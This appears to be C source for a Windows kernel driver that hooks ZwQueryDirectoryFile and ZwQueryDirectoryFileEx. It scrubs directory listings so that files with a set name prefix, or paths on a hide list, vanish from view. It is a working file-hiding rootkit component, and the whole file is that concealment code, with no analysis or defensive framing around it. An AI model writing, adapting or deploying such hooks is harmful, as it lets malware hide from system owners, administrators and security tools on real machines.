#include "filehidehooks.h"


#pragma warning(disable:4996) 

#define FileVolumeNameInformation 58 // For FILE_INFORMATION_CLASS type that's "reserved" for system use by windows.


#ifndef _FILE_BOTH_DIR_INFORMATION_
#define _FILE_BOTH_DIR_INFORMATION_
typedef struct _FILE_BOTH_DIR_INFORMATION {
	ULONG         NextEntryOffset;
	ULONG         FileIndex;
	LARGE_INTEGER CreationTime;
	LARGE_INTEGER LastAccessTime;
	LARGE_INTEGER LastWriteTime;
	LARGE_INTEGER ChangeTime;
	LARGE_INTEGER EndOfFile;
	LARGE_INTEGER AllocationSize;
	ULONG         FileAttributes;
	ULONG         FileNameLength;
	ULONG         EaSize;
	CCHAR         ShortNameLength;
	WCHAR         ShortName[12];
	WCHAR         FileName[1];
} FILE_BOTH_DIR_INFORMATION, * PFILE_BOTH_DIR_INFORMATION;
#endif

#ifndef _FILE_ID_BOTH_DIR_INFORMATION_
#define _FILE_ID_BOTH_DIR_INFORMATION_
typedef struct _FILE_ID_BOTH_DIR_INFORMATION {
	ULONG         NextEntryOffset;
	ULONG         FileIndex;
	LARGE_INTEGER CreationTime;
	LARGE_INTEGER LastAccessTime;
	LARGE_INTEGER LastWriteTime;
	LARGE_INTEGER ChangeTime;
	LARGE_INTEGER EndOfFile;
	LARGE_INTEGER AllocationSize;
	ULONG         FileAttributes;
	ULONG         FileNameLength;
	ULONG         EaSize;
	CCHAR         ShortNameLength;
	WCHAR         ShortName[12];
	LARGE_INTEGER FileId;
	WCHAR         FileName[1];
} FILE_ID_BOTH_DIR_INFORMATION, * PFILE_ID_BOTH_DIR_INFORMATION;
#endif

#ifndef _FILE_ID_FULL_DIR_INFORMATION_
#define _FILE_ID_FULL_DIR_INFORMATION_
typedef struct _FILE_ID_FULL_DIR_INFORMATION {
	ULONG         NextEntryOffset;
	ULONG         FileIndex;
	LARGE_INTEGER CreationTime;
	LARGE_INTEGER LastAccessTime;
	LARGE_INTEGER LastWriteTime;
	LARGE_INTEGER ChangeTime;
	LARGE_INTEGER EndOfFile;
	LARGE_INTEGER AllocationSize;
	ULONG         FileAttributes;
	ULONG         FileNameLength;
	ULONG         EaSize;
	LARGE_INTEGER FileId;
	WCHAR         FileName[1];
} FILE_ID_FULL_DIR_INFORMATION, * PFILE_ID_FULL_DIR_INFORMATION;
#endif

#ifndef _FILE_DIRECTORY_INFORMATION_
#define _FILE_DIRECTORY_INFORMATION_
typedef struct _FILE_DIRECTORY_INFORMATION {
	ULONG         NextEntryOffset;
	ULONG         FileIndex;
	LARGE_INTEGER CreationTime;
	LARGE_INTEGER LastAccessTime;
	LARGE_INTEGER LastWriteTime;
	LARGE_INTEGER ChangeTime;
	LARGE_INTEGER EndOfFile;
	LARGE_INTEGER AllocationSize;
	ULONG         FileAttributes;
	ULONG         FileNameLength;
	WCHAR         FileName[1];
} FILE_DIRECTORY_INFORMATION, * PFILE_DIRECTORY_INFORMATION;
#endif

#ifndef _FILE_FULL_DIR_INFORMATION_
#define _FILE_FULL_DIR_INFORMATION_
typedef struct _FILE_FULL_DIR_INFORMATION {
	ULONG         NextEntryOffset;
	ULONG         FileIndex;
	LARGE_INTEGER CreationTime;
	LARGE_INTEGER LastAccessTime;
	LARGE_INTEGER LastWriteTime;
	LARGE_INTEGER ChangeTime;
	LARGE_INTEGER EndOfFile;
	LARGE_INTEGER AllocationSize;
	ULONG         FileAttributes;
	ULONG         FileNameLength;
	ULONG         EaSize;
	WCHAR         FileName[1];
} FILE_FULL_DIR_INFORMATION, * PFILE_FULL_DIR_INFORMATION;
#endif

#ifndef _FILE_NAMES_INFORMATION_
#define _FILE_NAMES_INFORMATION_
typedef struct _FILE_NAMES_INFORMATION {
	ULONG NextEntryOffset;
	ULONG FileIndex;
	ULONG FileNameLength;
	WCHAR FileName[1];
} FILE_NAMES_INFORMATION, * PFILE_NAMES_INFORMATION;
#endif

#ifndef _FILE_VOLUME_NAME_INFORMATION_
#define _FILE_VOLUME_NAME_INFORMATION_
/// <summary>
/// A FILE_VOLUME_NAME_INFORMATION structure. This value is reserved for system use. This value is available starting with Windows 10.
/// </summary>
typedef struct _FILE_VOLUME_NAME_INFORMATION
{
	ULONG	DeviceNameLength;
	WCHAR	DeviceName[1];
} FILE_VOLUME_NAME_INFORMATION, * PFILE_VOLUME_NAME_INFORMATION;
#endif


/* Support functions. */
/// <summary>
/// Gets a file name from FileInformation and puts it in the 'name' param pointer.
/// </summary>
/// <param name="FileInformationClass">FileInformationClass Object</param>
/// <param name="FileInformation">FileInformation Object</param>
/// <param name="name">Pointer to WCHAR variable to hold the filename.</param>
/// <param name="fileNameLength">Pointer to ULONG variable to hold the length in characters of the filename.</param>
void GetFileName(FILE_INFORMATION_CLASS FileInformationClass, PVOID FileInformation, PWCHAR name, PULONG fileNameLength)
{
	PWCHAR fileName = NULL;
	*fileNameLength = 0;

	switch (FileInformationClass)
	{
	case FileBothDirectoryInformation:
	{
		PFILE_BOTH_DIR_INFORMATION data = (PFILE_BOTH_DIR_INFORMATION)FileInformation;
		fileName = data->FileName;
		*fileNameLength = data->FileNameLength;
	}
	break;

	case FileDirectoryInformation:
	{
		PFILE_DIRECTORY_INFORMATION data = (PFILE_DIRECTORY_INFORMATION)FileInformation;
		fileName = data->FileName;
		*fileNameLength = data->FileNameLength;
	}
	break;

	case FileFullDirectoryInformation:
	{
		PFILE_FULL_DIR_INFORMATION data = (PFILE_FULL_DIR_INFORMATION)FileInformation;
		fileName = data->FileName;
		*fileNameLength = data->FileNameLength;
	}
	break;

	case FileIdBothDirectoryInformation:
	{
		PFILE_ID_BOTH_DIR_INFORMATION data = (PFILE_ID_BOTH_DIR_INFORMATION)FileInformation;
		fileName = data->FileName;
		*fileNameLength = data->FileNameLength;
	}
	break;

	case FileIdFullDirectoryInformation:
	{
		PFILE_ID_FULL_DIR_INFORMATION data = (PFILE_ID_FULL_DIR_INFORMATION)FileInformation;
		fileName = data->FileName;
		*fileNameLength = data->FileNameLength;
	}
	break;

	case FileNamesInformation:
	{
		PFILE_NAMES_INFORMATION data = (PFILE_NAMES_INFORMATION)FileInformation;
		fileName = data->FileName;
		*fileNameLength = data->FileNameLength;
	}
	break;
	}

	if (fileName && *fileNameLength > 0)
	{
		*fileNameLength /= sizeof(WCHAR);
		// FIXED: Swapped out wmemcpy for native kernel RtlCopyMemory
		RtlCopyMemory(name, fileName, *fileNameLength * sizeof(WCHAR));
		ForceNullTerminationWide(name, *fileNameLength);
	}
}

void GetDirectory(HANDLE FileHandle, PWCHAR directory)
{
	IO_STATUS_BLOCK queryIoStatusBlock;
	PFILE_NAME_INFORMATION queryFileNameInformation;
	SIZE_T allocSize = sizeof(FILE_NAME_INFORMATION) + MAX_PATH * sizeof(WCHAR);
	ULONG tag = 'pDir';
	NTSTATUS queryStatus;

	// FIXED: Replaced ExAllocatePool2 with legacy-compatible ExAllocatePoolWithTag
	queryFileNameInformation = (PFILE_NAME_INFORMATION)ExAllocatePoolWithTag(NonPagedPool, allocSize, tag);

	if (queryFileNameInformation != NULL)
	{
		RtlZeroMemory(queryFileNameInformation, allocSize);
		queryStatus = ZwQueryInformationFile(
			FileHandle,
			&queryIoStatusBlock,
			queryFileNameInformation,
			(ULONG)allocSize,
			FileNameInformation);

		if (NT_SUCCESS(queryStatus) && queryFileNameInformation->FileName && queryFileNameInformation->FileNameLength > 0)
		{
			// FIXED: Swapped out wmemcpy for native kernel RtlCopyMemory
			RtlCopyMemory(directory, queryFileNameInformation->FileName, queryFileNameInformation->FileNameLength);
			ForceNullTerminationWide(directory, queryFileNameInformation->FileNameLength / sizeof(WCHAR));
		}

		ExFreePoolWithTag(queryFileNameInformation, tag);
	}
}

void GetVolume(HANDLE FileHandle, PWCHAR volume)
{
	IO_STATUS_BLOCK queryIoStatusBlock;
	PFILE_VOLUME_NAME_INFORMATION queryVolumeFileNameInformation;
	SIZE_T allocSize = sizeof(FILE_VOLUME_NAME_INFORMATION) + MAX_PATH * sizeof(WCHAR);
	ULONG tag = 'pVol';
	NTSTATUS queryStatus;

	// FIXED: Replaced ExAllocatePool2 with legacy-compatible ExAllocatePoolWithTag
	queryVolumeFileNameInformation = (PFILE_VOLUME_NAME_INFORMATION)ExAllocatePoolWithTag(NonPagedPool, allocSize, tag);

	if (queryVolumeFileNameInformation != NULL)
	{
		RtlZeroMemory(queryVolumeFileNameInformation, allocSize);
		queryStatus = ZwQueryInformationFile(
			FileHandle,
			&queryIoStatusBlock,
			queryVolumeFileNameInformation,
			(ULONG)allocSize,
			FileVolumeNameInformation);

		if (NT_SUCCESS(queryStatus) && queryVolumeFileNameInformation->DeviceName && queryVolumeFileNameInformation->DeviceNameLength > 0)
		{
			// FIXED: Swapped out wmemcpy for native kernel RtlCopyMemory
			RtlCopyMemory(volume, queryVolumeFileNameInformation->DeviceName, queryVolumeFileNameInformation->DeviceNameLength);
			ForceNullTerminationWide(volume, queryVolumeFileNameInformation->DeviceNameLength / sizeof(WCHAR));
		}

		ExFreePoolWithTag(queryVolumeFileNameInformation, tag);
	}
}

/// <summary>
/// Fills the path with the volume name and the directory name.
/// e.g. `\Device\HarddiskVolume2\Users\Folder\`
/// </summary>
/// <param name="FileHandle">FileHandle that contains the path information.</param>
/// <param name="path">Pointer to WCHAR list that holds the path value.</param>
void GetPath(HANDLE FileHandle, PWCHAR path)
{
	WCHAR dir[MAX_PATH] = { 0 };
	GetVolume(FileHandle, path);
	GetDirectory(FileHandle, dir);
	if (wcscmp(dir, L"\\\0")) // Checks if the returned directory path is root directory `\` If it is, there's no need to append `\`
		wcscat(dir, L"\\\0"); // Appends `\` + terminating null byte to the path
	wcscat(path, dir);
}

/// <summary>
/// Checks if a file should be hidden.
/// </summary>
/// <param name="path">Full path of the file.</param>
/// <param name="name">Name of the file.</param>
/// <param name="nameLength">Length of the name of the file.</param>
/// <returns>True if the file needs to be hidden. Otherwise False.</returns>
BOOLEAN CheckHideFile(PWCHAR path, PWCHAR name, ULONG nameLength)
{
	// Check if the file name begins with the hide prefix.
	if (enableHidePrefix && nameLength >= wcslen(HIDE_PREFIX) && !wcsncmp(name, HIDE_PREFIX, wcslen(HIDE_PREFIX)))
		return TRUE;

	// Initializing variables.
	path_t pathObj;

	// Concatenates the path and the file name.
	wcscpy(pathObj.path, path);
	wcscat(pathObj.path, name);
	pathObj.length = (ULONG)wcslen(pathObj.path);
	ForceNullTerminationWide(pathObj.path, pathObj.length);

	// Check if the path is inside the hide list. If it is, return True.
	if (FindInArray(&hidePathsArr, pathObj) != -1)
		return TRUE;

	return FALSE;
}

/// <summary>
/// Iterates over the queried files and hides them accordingly.
/// </summary>
NTSTATUS FilteringProccess(NTSTATUS status, HANDLE FileHandle, PIO_STATUS_BLOCK IoStatusBlock, PVOID FileInformation, FILE_INFORMATION_CLASS FileInformationClass, ULONG Length)
{
	// Checks if the original query failed. If it does, return the fail status.
	if (!NT_SUCCESS(status))
		return status;

	// Check if the original query returned any data. If it doesn't, return the status code.
	if (IoStatusBlock->Information <= 0)
		return status;

	// Filter only if the information need to be filtered. If it doesn't need filtering, return the status code.
	if (!(FileInformationClass == FileBothDirectoryInformation ||
		FileInformationClass == FileDirectoryInformation ||
		FileInformationClass == FileFullDirectoryInformation ||
		FileInformationClass == FileIdBothDirectoryInformation ||
		FileInformationClass == FileIdFullDirectoryInformation ||
		FileInformationClass == FileNamesInformation))
		return status;

	// Start the filtering process.
	PGENERAL_INFORMATION current = (PGENERAL_INFORMATION)FileInformation; // A pointer to a buffer that holds the desired information about the file.
	PGENERAL_INFORMATION previous = NULL;
	ULONG nextEntryOffset;
	ULONG currentNameLength = 0;
	WCHAR currentName[MAX_PATH] = { 0 };
	WCHAR currentPath[MAX_PATH] = { 0 };
	GetPath(FileHandle, currentPath);
	do
	{
		nextEntryOffset = current->NextEntryOffset; // Gets the next offset in the linked list.
		GetFileName(FileInformationClass, current, currentName, &currentNameLength); // Gets the current file name from the current FileInformation object.
		if (CheckHideFile(currentPath, currentName, currentNameLength))
		{
			//DbgPrintEx(0, 0, "Hiding file: %S%S", currentPath, currentName);
			if (nextEntryOffset) // If not last block
			{
				memmove(current, (PUCHAR)current + nextEntryOffset, (ULONGLONG)(Length - ((ULONGLONG)current - (ULONGLONG)FileInformation) - nextEntryOffset)); // Cuts off current item from the linked list by replacing it with the next item in the linked list.
				IoStatusBlock->Information -= nextEntryOffset;
				continue;
			}
			else
			{
				if (current != FileInformation)
				{
					previous->NextEntryOffset = 0; // Cuts off current item from the linked list by ending the linked list at the previous item.
					IoStatusBlock->Information -= nextEntryOffset;
				}
				else
					status = STATUS_NO_MORE_FILES;

				break;
			}
		}

		// Moves to the next item in the files linked list as pointed by the FileInformation object.
		previous = current;
		current = (PGENERAL_INFORMATION)((PUCHAR)current + nextEntryOffset);

	} while (nextEntryOffset);

	return status;
}
/* ============================================================================
   HOOK ENGINE INTERCEPTORS (PROXY FUNCTIONS)
   ============================================================================ */

NTSTATUS NTAPI HookZwQueryDirectoryFile(
	HANDLE FileHandle,
	HANDLE Event,
	PIO_APC_ROUTINE ApcRoutine,
	PVOID ApcContext,
	PIO_STATUS_BLOCK IoStatusBlock,
	PVOID FileInformation,
	ULONG Length,
	FILE_INFORMATION_CLASS FileInformationClass,
	BOOLEAN ReturnSingleEntry,
	PUNICODE_STRING FileName,
	BOOLEAN RestartScan)
{
	// NO PAUSING REQUIRED: Execute the real Windows call securely via the trampoline stub
	NTSTATUS status = oldZwQueryDirectoryFile(
		FileHandle,
		Event,
		ApcRoutine,
		ApcContext,
		IoStatusBlock,
		FileInformation,
		Length,
		FileInformationClass,
		ReturnSingleEntry,
		FileName,
		RestartScan
	);

	// Apply . customized linked-list filters to scrub specific files out of view
	status = FilteringProccess(status, FileHandle, IoStatusBlock, FileInformation, FileInformationClass, Length);

	return status;
}

NTSTATUS NTAPI HookZwQueryDirectoryFileEx(
	HANDLE FileHandle,
	HANDLE Event,
	PIO_APC_ROUTINE ApcRoutine,
	PVOID ApcContext,
	PIO_STATUS_BLOCK IoStatusBlock,
	PVOID FileInformation,
	ULONG Length,
	FILE_INFORMATION_CLASS FileInformationClass,
	ULONG QueryFlags,
	PUNICODE_STRING FileName)
{
	// Safety check if the function was missing on this OS level (e.g. Server 2016)
	if (oldZwQueryDirectoryFileEx == NULL) {
		return STATUS_NOT_SUPPORTED;
	}

	// NO PAUSING REQUIRED: Execute securely via the Ex trampoline stub
	NTSTATUS status = oldZwQueryDirectoryFileEx(
		FileHandle,
		Event,
		ApcRoutine,
		ApcContext,
		IoStatusBlock,
		FileInformation,
		Length,
		FileInformationClass,
		QueryFlags,
		FileName
	);

	status = FilteringProccess(status, FileHandle, IoStatusBlock, FileInformation, FileInformationClass, Length);

	return status;
}
